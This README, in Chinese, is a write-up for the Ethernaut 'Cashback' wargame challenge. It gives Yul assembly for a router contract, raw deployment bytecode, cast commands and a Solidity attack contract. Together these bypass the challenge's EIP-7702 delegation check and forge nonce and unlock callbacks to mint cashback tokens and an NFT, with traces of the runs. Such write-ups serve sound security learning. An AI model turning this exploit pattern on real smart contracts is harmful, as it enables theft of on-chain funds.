# ethernaut Cashback better

[中文](README_CN.md) [english](README.md)

参考：@Maksandre 的 [Exploiting EIP-7702 Delegation in the Ethernaut Cashback Challenge — A Step-by-Step Writeup](https://hackernoon.com/exploiting-eip-7702-delegation-in-the-ethernaut-cashback-challenge-a-step-by-step-writeup)

本文展示了对 `accrueCashback` 攻击的改进。作者：0xcBE4Fa4369B5AaEC428756dB8fa4A96E29E205e6

## 原 Writeup 的局限性

1. 当攻击 `function accrueCashback(Currency currency, uint256 amount) external` 时，你必须逐个修补 payload，并加上部署字节码的前缀进行调试。Payload 太太太长了，非常痛苦。
2. 正如文章所说，`payload[0x03:0x17]` 可能会破坏字节码格式。填充长度是不可预测的，这带来了更多的痛苦。

## 解决方案

使用 Yul 汇编！

```yul
{
    /* [0x00 - 0x16] 
       3bytes: jump
       20bytes: address(raw data)
    */
    verbatim_0i_0o(hex"603856") // push1 0x38; jump
    verbatim_0i_0o(hex"2B96332496109Bf9435577936b090bd37e43F027") // cashback address
    /* [0x17 - 0x37]
       32bytes: JUMPDEST padding
    */
    verbatim_0i_0o(hex"5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b")

    // [0x38] REAL landing
    verbatim_0i_0o(hex"5b")

    /* real logic area */
    
    let cashback := 0x2B96332496109Bf9435577936b090bd37e43F027 // cashback address
    let targetAddr := 0xA428b3c936FF14dD8d99F9c9e1a97AD9dAbd97d3 // real attack contract address
    
    // 1. Get calldata length and copy to memory
    let size := calldatasize()
    calldatacopy(0, 0, size)
    // 2. Extract function selector (first 4 bytes)
    // shr(224, ...) is shifting a 32-byte word right by 224 bits, leaving the leftmost 32 bits (4 bytes)
    let selector := shr(224, calldataload(0))
    let result
    
    switch selector
    // 3. Conditional judgment: If it is the selector `0xebc39613` for `accrueCashback(Currency currency, uint256 amount)`
    case 0xebc39613 {
        // Execute normal CALL (msg.sender will become the current contract)
        // Parameters: gas, addr, value, in_offset, in_size, out_offset, out_size
        result := call(gas(), cashback, 0, 0, size, 0, 0)
    }
    default {
        // Execute DELEGATECALL (msg.sender remains the original caller)
        // Parameters: gas, addr, in_offset, in_size, out_offset, out_size
        result := delegatecall(gas(), targetAddr, 0, size, 0, 0)
    }
    // 4. Process return data
    let respSize := returndatasize()
    returndatacopy(0, 0, respSize)
    // 5. Result handling
    switch result
    case 0 { revert(0, respSize) }
    default { return(0, respSize) }
}
```

我们写一个迷你 contract router！

1. `Cashback.onlyDelegatedToCashback` 会检查 `msg.sender.code[0x03:0x17]`，所以在汇编中硬编码。
2. 为了避免 `cashback address` 破坏字节码解析，做填充时考虑最坏的情况。如果 `cashback address` 的最后一个字节是 `push 32`，我们需要做 32 字节的填充，我使用 `0x5B JUMPDEST`。
3. 在真正的逻辑中，如果函数选择器指向 `accrueCashback`，则 `call` `cashback address`。否则，`DELEGATECALL` `real attack contract address`。

> `delegatecall` 很 **重要** ，因为代币和 NFT 是铸造给 mini router的，需要使用 `delegatecall` 来提取这些币。

## 部署

在 `Remix` 中编译代码，我们可以获得合约的字节码，复制到 https://www.evm.codes/playground 中检查一下。

还差一步，$$\text{Creation Code} = \text{Constructor Logic} + \text{Runtime Code (as data)}$$

我们需要添加创建合约的前缀：`60{NN}8060093d393df3`，其中 `{NN}` 是 Remix 生成的字节码的长度。

> 前缀由 LLM 生成。

```bash
cast send --rpc-url $RPC --private-key $PRIVATE_KEY --create 60C48060093d393df36038562b96332496109bf9435577936b090bd37e43f0275b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b73a428b3c936ff14dd8d99f9c9e1a97ad9dabd97d3732b96332496109bf9435577936b090bd37e43f02736805f5f375f3560e01c5f8163ebc39613811460a4575f5f855f895af4915060af565b5f5f855f5f895af191505b503d805f5f3e815f811460c057815ff35b815ffd
# contractAddress      0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01
```

## 利用

向 mini router 发送两个 exploit。

```bash
cast send 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01 "accrueCashback(address,uint256)" 0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee 200000000000000000000 --rpc-url $RPC --private-key $PRIVATE_KEY
cast send 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01 "accrueCashback(address,uint256)" 0x13aaf3218facf57cfbf5925e15433307b59bcc37 25000000000000000000000 --rpc-url $RPC --private-key $PRIVATE_KEY
```

我认为这个router的设计令人困惑但很精妙，它可以将 **整个** calldata 传输到另一个合约。

1. `EOA -> mini_router.accrueCashback`：路由合约将 `call` `cashback`，这将绕过 `Cashback.onlyDelegatedToCashback`。
2. `cashback.onlyUnlocked -> mini_router.isUnlocked`：路由合约将 `delegatecall` `real_attack`。在 `real_attack` 合约中，我们可以让它总是返回 true，绕过了 `cashback.onlyUnlocked`。
3. `cashback.accrueCashback -> mini_router.consumeNonce`：路由合约将 `delegatecall` `consumeNonce`。在 `real_attack` 合约中，我们可以让它返回 10000 和 0，可以铸造一个 NFT 且不会铸造两次。

**重要**：别忘了将所有代币和 NFT 从 mini router 提取到 EOA。

```bash
cast send 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01 "withdraw(address)" 0xcBE4Fa4369B5AaEC428756dB8fa4A96E29E205e6 --rpc-url $RPC --private-key $PRIVATE_KEY
# (await contract.balanceOf(player, '0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee')).toString()
# '1000000000000000000'
# (await contract.balanceOf(player, '0x13aaf3218facf57cfbf5925e15433307b59bcc37')).toString()
# '500000000000000000000'
# And 1 NFT for mini router
```

真正的攻击合约如下：

```sol
// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {Currency, Cashback} from "./Cashback.sol";
contract AccrueCashbackAttack {
    Currency public constant NATIVE_CURRENCY = Currency.wrap(0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE);
    Currency public constant FREEDOM_COIN = Currency.wrap(0x13AaF3218Facf57CfBf5925E15433307b59BCC37);
    Cashback public constant CASHBACK_INSTANCE = Cashback(payable(0x2B96332496109Bf9435577936b090bd37e43F027));
    bool nftMinted;
    function withdraw(address player) external {
        uint256 nativeMaxCashback = CASHBACK_INSTANCE.maxCashback(NATIVE_CURRENCY);
        uint256 freeMaxCashback = CASHBACK_INSTANCE.maxCashback(FREEDOM_COIN); 
        // Transfer cashback tokens from attack contract to player
        CASHBACK_INSTANCE.safeTransferFrom(address(this), player, NATIVE_CURRENCY.toId(), nativeMaxCashback, "");
        CASHBACK_INSTANCE.safeTransferFrom(address(this), player, FREEDOM_COIN.toId(), freeMaxCashback, "");
        // Transfer the SuperCashback NFT (minted with the attack contract's address as ID)
        IERC721 superCashbackNFT = IERC721(CASHBACK_INSTANCE.superCashbackNFT());
        superCashbackNFT.transferFrom(address(this), player, uint256(uint160(address(this))));
    }
    function isUnlocked() public pure returns (bool) {
        return true;
    }
    function consumeNonce() external returns (uint256) {
        // We can mint only one NFT, because they are minted with id of the contract 
        if (nftMinted) { 
              return 0;
        }
        nftMinted = true;
        return 10_000;
    }
}
```

## 日志

```
$ cast call 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01 "accrueCashback(address,uint256)" 0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee 200000000000000000000 --trace --rpc-url $RPC
Traces:
  [113374] 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01::ebc39613(000000000000000000000000eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee00000000000000000000000000000000000000000000000ad78ebc5ac6200000)
    ├─ [110591] 0x2B96332496109Bf9435577936b090bd37e43F027::ebc39613(000000000000000000000000eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee00000000000000000000000000000000000000000000000ad78ebc5ac6200000)
    │   ├─ [3164] 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01::isUnlocked() [staticcall] 
    │   │   ├─ [382] 0xA428b3c936FF14dD8d99F9c9e1a97AD9dAbd97d3::isUnlocked() [delegatecall]
    │   │   │   └─ ← [Return] 0x0000000000000000000000000000000000000000000000000000000000000001
    │   │   └─ ← [Return] 0x0000000000000000000000000000000000000000000000000000000000000001
    │   ├─ [22912] 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01::consumeNonce()
    │   │   ├─ [22630] 0xA428b3c936FF14dD8d99F9c9e1a97AD9dAbd97d3::consumeNonce() [delegatecall]
    │   │   │   └─ ← [Return] 0x0000000000000000000000000000000000000000000000000000000000002710
    │   │   └─ ← [Return] 0x0000000000000000000000000000000000000000000000000000000000002710
    │   ├─ emit TransferSingle(param0: 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01, param1: 0x0000000000000000000000000000000000000000, param2: 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01, param3: 1364068194842176056990105843868530818345537040110 [1.364e48], param4: 1000000000000000000 [1e18])
    │   ├─ [49357] 0x3aEF2132886B8F1361a01743d94b084FF3D2Fe43::mint(0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01)
    │   │   ├─ emit Transfer(param0: 0x0000000000000000000000000000000000000000, param1: 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01, param2: 196288881199356240569976484393280643306079476481 [1.962e47])
    │   │   └─ ← [Stop]
    │   └─ ← [Stop]
    └─ ← [Return]

Transaction successfully executed.
Gas used: 135018
$ cast call 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01 "accrueCashback(address,uint256)" 0x13aaf3218facf57cfbf5925e15433307b59bcc37 25000000000000000000000 --trace --rpc-url $RPC
Traces:
  [113374] 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01::ebc39613(00000000000000000000000013aaf3218facf57cfbf5925e15433307b59bcc3700000000000000000000000000000000000000000000054b40b1f852bda00000)
    ├─ [110591] 0x2B96332496109Bf9435577936b090bd37e43F027::ebc39613(00000000000000000000000013aaf3218facf57cfbf5925e15433307b59bcc3700000000000000000000000000000000000000000000054b40b1f852bda00000)
    │   ├─ [3164] 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01::isUnlocked() [staticcall] 
    │   │   ├─ [382] 0xA428b3c936FF14dD8d99F9c9e1a97AD9dAbd97d3::isUnlocked() [delegatecall]
    │   │   │   └─ ← [Return] 0x0000000000000000000000000000000000000000000000000000000000000001
    │   │   └─ ← [Return] 0x0000000000000000000000000000000000000000000000000000000000000001
    │   ├─ [22912] 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01::consumeNonce()
    │   │   ├─ [22630] 0xA428b3c936FF14dD8d99F9c9e1a97AD9dAbd97d3::consumeNonce() [delegatecall]
    │   │   │   └─ ← [Return] 0x0000000000000000000000000000000000000000000000000000000000002710
    │   │   └─ ← [Return] 0x0000000000000000000000000000000000000000000000000000000000002710
    │   ├─ emit TransferSingle(param0: 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01, param1: 0x0000000000000000000000000000000000000000, param2: 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01, param3: 112283131035180340574928851780832158872147577911 [1.122e47], param4: 500000000000000000000 [5e20])
    │   ├─ [49357] 0x3aEF2132886B8F1361a01743d94b084FF3D2Fe43::mint(0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01)
    │   │   ├─ emit Transfer(param0: 0x0000000000000000000000000000000000000000, param1: 0x2261e5D9729aE415E9Aa86C4bFb05A47eE795b01, param2: 196288881199356240569976484393280643306079476481 [1.962e47])
    │   │   └─ ← [Stop]
    │   └─ ← [Stop]
    └─ ← [Return]


Transaction successfully executed.
Gas used: 135030
```

